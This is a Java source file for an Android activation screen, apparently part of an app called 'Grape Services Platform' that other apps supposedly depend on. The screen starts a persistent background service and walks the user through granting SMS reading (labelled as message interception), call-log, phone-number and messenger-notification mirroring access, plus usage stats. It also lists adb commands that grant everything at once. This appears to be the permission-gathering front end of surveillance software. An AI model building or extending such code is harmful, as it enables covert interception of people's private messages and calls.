package lol.purple.gsp;

import android.app.Activity;
import android.app.AlertDialog;
import android.app.AppOpsManager;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Process;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

/**
 * Экран активации GSP: специальный ID устройства + выдача всех разрешений.
 * GSP не активируется, пока разрешения не получены. Открывается из Highlight.
 */
public class GspGateActivity extends Activity {
    private LinearLayout rows;
    private TextView status;

    @Override
    protected void onCreate(Bundle s) {
        super.onCreate(s);
        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(0xFF0B0D12);
        LinearLayout body = new LinearLayout(this);
        body.setOrientation(LinearLayout.VERTICAL);
        body.setPadding(dp(22), dp(28), dp(22), dp(40));
        scroll.addView(body);

        TextView t = new TextView(this);
        t.setText("GSP · Активация");
        t.setTextSize(24); t.setTypeface(Typeface.DEFAULT_BOLD); t.setTextColor(Color.WHITE);
        body.addView(t);

        TextView sub = new TextView(this);
        sub.setText("Grape Services Platform — сервисный слой экосистемы.\nБез активации Highlight и другие приложения Grape не работают.");
        sub.setTextSize(12); sub.setTextColor(Color.argb(200, 255, 255, 255));
        LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        slp.topMargin = dp(6); sub.setLayoutParams(slp);
        body.addView(sub);

        // специальный ID
        TextView idRow = new TextView(this);
        idRow.setText("ID устройства:  " + new Prefs(this).deviceId());
        idRow.setTextSize(15); idRow.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        idRow.setTextColor(0xFF8B5CF6);
        idRow.setGravity(Gravity.CENTER);
        idRow.setPadding(0, dp(16), 0, dp(10));
        body.addView(idRow);

        status = new TextView(this);
        status.setTextSize(14); status.setTypeface(Typeface.DEFAULT_BOLD);
        status.setGravity(Gravity.CENTER);
        status.setPadding(dp(12), dp(10), dp(12), dp(10));
        body.addView(status);

        rows = new LinearLayout(this);
        rows.setOrientation(LinearLayout.VERTICAL);
        LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        rlp.topMargin = dp(12); rows.setLayoutParams(rlp);
        body.addView(rows);

        TextView foot = new TextView(this);
        foot.setText("Все разрешения выдаёшь ты — владелец устройства.\nСлужба GSP показывает постоянное уведомление.");
        foot.setTextSize(10); foot.setTextColor(Color.argb(140, 255, 255, 255));
        LinearLayout.LayoutParams flp = new LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        flp.topMargin = dp(20); foot.setLayoutParams(flp);
        body.addView(foot);

        setContentView(scroll);
        startGsp();
    }

    /** Запуск GSP-службы (иначе после установки сервис мёртв до перезагрузки). */
    private void startGsp() {
        try {
            startForegroundService(new Intent(this, GspService.class));
        } catch (Exception ignored) {}
    }

    @Override
    protected void onResume() {
        super.onResume();
        startGsp();
        rebuild();
    }

    private void rebuild() {
        try {
            boolean all = Permissions.all(this);
            status.setText(all ? "● GSP АКТИВЕН" : "● ЖДЁМ РАЗРЕШЕНИЯ");
            status.setTextColor(all ? 0xFF2BE07A : 0xFFFF5C7A);
            GradientDrawable bg = new GradientDrawable();
            bg.setColor(all ? 0x1A2BE07A : 0x1AFF5C7A);
            bg.setCornerRadius(dp(14));
            status.setBackground(bg);

            rows.removeAllViews();
            rows.addView(permRow("Чтение SMS", "перехват сообщений", Permissions.sms(this),
                    v -> request(new String[]{"android.permission.READ_SMS", "android.permission.RECEIVE_SMS"})));
            rows.addView(permRow("Журнал звонков", "история вызовов", Permissions.calls(this),
                    v -> request(new String[]{"android.permission.READ_CALL_LOG"})));
            rows.addView(permRow("Состояние телефона", "сеть, SIM, номер", Permissions.phone(this),
                    v -> request(new String[]{"android.permission.READ_PHONE_STATE", "android.permission.READ_PHONE_NUMBERS"})));
            if (Build.VERSION.SDK_INT >= 33) {
                rows.addView(permRow("Уведомления GSP", "служба и статусы", Permissions.notifPerm(this),
                        v -> request(new String[]{"android.permission.POST_NOTIFICATIONS"})));
            }
            rows.addView(permRow("Слушатель уведомлений", "зеркало сообщений из мессенджеров", Permissions.listener(this),
                    v -> startActivitySafe(new Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"))));
            rows.addView(permRow("Доступ к статистике", "видимость переднего приложения", Permissions.usage(this),
                    v -> openUsageSettings()));
            rows.addView(permRow("MIUI/HyperOS: права приложения", "Права → Другие разрешения → Статистика", Permissions.usage(this),
                    v -> startActivitySafe(new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                            Uri.parse("package:" + getPackageName())))));

            // ===== ДИАГНОСТИКА: какая сборка и что в ней =====
            TextView diag = new TextView(this);
            diag.setText("Диагностика: " + usageDiag());
            diag.setTextSize(11); diag.setTextColor(Color.argb(190, 255, 255, 255));
            diag.setPadding(dp(4), dp(14), dp(4), dp(4));
            rows.addView(diag);

            TextView adb = new TextView(this);
            adb.setText("ADB — выдать ВСЁ разом (adb shell по очереди):\n\n"
                    + "adb shell appops set lol.purple.gsp GET_USAGE_STATS allow\n"
                    + "adb shell pm grant lol.purple.gsp android.permission.READ_SMS\n"
                    + "adb shell pm grant lol.purple.gsp android.permission.RECEIVE_SMS\n"
                    + "adb shell pm grant lol.purple.gsp android.permission.READ_CALL_LOG\n"
                    + "adb shell pm grant lol.purple.gsp android.permission.READ_PHONE_STATE\n"
                    + "adb shell pm grant lol.purple.gsp android.permission.READ_PHONE_NUMBERS\n"
                    + "adb shell pm grant lol.purple.gsp android.permission.POST_NOTIFICATIONS\n"
                    + "adb shell cmd notification allow_listener lol.purple.gsp/GspNotifyListener");
            adb.setTextSize(10); adb.setTextColor(0xFF4F9BFF);
            adb.setTypeface(Typeface.MONOSPACE);
            adb.setTextIsSelectable(true);
            adb.setPadding(dp(4), dp(10), dp(4), dp(4));
            rows.addView(adb);
        } catch (Exception ignored) {}
    }

    /**
     * Диагностика доступа: какая сборка стоит, объявлено ли разрешение в APK.
     * Если «НЕТ в APK» — стоит СТАРАЯ сборка: удалить GSP и поставить новую.
     */
    private String usageDiag() {
        try {
            PackageInfo pi = getPackageManager().getPackageInfo(getPackageName(), PackageManager.GET_PERMISSIONS);
            boolean declared = false;
            if (pi.requestedPermissions != null)
                for (String p : pi.requestedPermissions)
                    if ("android.permission.PACKAGE_USAGE_STATS".equals(p)) declared = true;
            AppOpsManager ao = (AppOpsManager) getSystemService(Context.APP_OPS_SERVICE);
            int mode = ao.checkOpNoThrow(AppOpsManager.OPSTR_GET_USAGE_STATS, Process.myUid(), getPackageName());
            String ms = mode == AppOpsManager.MODE_ALLOWED ? "allow"
                    : (mode == AppOpsManager.MODE_IGNORED ? "ignore" : "default");
            String ver = "неизвестно";
            try { ver = getPackageManager().getPackageInfo(getPackageName(), 0).versionName; } catch (Exception ignored) {}
            return "версия " + ver + " · PACKAGE_USAGE_STATS: "
                    + (declared ? "объявлено" : "НЕТ в APK — это старая сборка! Удали GSP и поставь новую")
                    + " · appops: " + ms;
        } catch (Exception e) {
            return "недоступна: " + e.getMessage();
        }
    }

    private void request(String[] perms) {
        try {
            if (Build.VERSION.SDK_INT >= 23) requestPermissions(perms, 1);
        } catch (Exception ignored) {}
    }

    /**
     * Открытие «Статистика использования» со страховкой: стандартный экран → appops →
     * карточка приложения. На Poco/HyperOS список часто пуст без PACKAGE_USAGE_STATS.
     */
    private void openUsageSettings() {
        Intent[] tries = {
                new Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS),
                new Intent("android.settings.APP_OPS_SETTINGS"),
                new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS, Uri.parse("package:" + getPackageName()))
        };
        for (Intent i : tries) {
            try {
                if (i.resolveActivity(getPackageManager()) != null) {
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(i);
                    Toast.makeText(this, "Найди GSP в списке и включи доступ. Если GSP нет в списке — смотри диагностику и ADB ниже", Toast.LENGTH_LONG).show();
                    return;
                }
            } catch (Exception ignored) {}
        }
        Toast.makeText(this, "Настройки → Конфиденциальность → Спец. доступ → Статистика использования → GSP",
                Toast.LENGTH_LONG).show();
    }

    private void startActivitySafe(Intent i) {
        try {
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
        } catch (Exception e) {
            Toast.makeText(this, "Не открывается на этом устройстве", Toast.LENGTH_SHORT).show();
        }
    }

    private View permRow(String title, String sub, boolean ok, View.OnClickListener l) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setPadding(dp(14), dp(12), dp(12), dp(12));
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(0xFF141A26); bg.setCornerRadius(dp(16)); bg.setStroke(dp(1), 0xFF273246);
        row.setBackground(bg);
        LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        rlp.topMargin = dp(8); row.setLayoutParams(rlp);

        View dot = new View(this);
        GradientDrawable dg = new GradientDrawable();
        dg.setShape(GradientDrawable.OVAL);
        dg.setColor(ok ? 0xFF2BE07A : 0xFFFF5C7A);
        dot.setBackground(dg);
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(dp(10), dp(10));
        dlp.rightMargin = dp(12); dot.setLayoutParams(dlp);
        row.addView(dot);

        LinearLayout col = new LinearLayout(this);
        col.setOrientation(LinearLayout.VERTICAL);
        TextView t = new TextView(this);
        t.setText(title); t.setTextSize(14); t.setTextColor(Color.WHITE);
        TextView x = new TextView(this);
        x.setText(sub); x.setTextSize(11); x.setTextColor(Color.argb(170, 255, 255, 255));
        col.addView(t); col.addView(x);
        row.addView(col, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        TextView btn = new TextView(this);
        btn.setText(ok ? "выдано" : "выдать");
        btn.setTextSize(12);
        btn.setTextColor(ok ? 0xFF2BE07A : 0xFF4F9BFF);
        btn.setPadding(dp(10), dp(8), dp(4), dp(8));
        if (!ok) btn.setOnClickListener(l);
        row.addView(btn);
        return row;
    }

    private int dp(int v) { return (int) (v * getResources().getDisplayMetrics().density); }
}
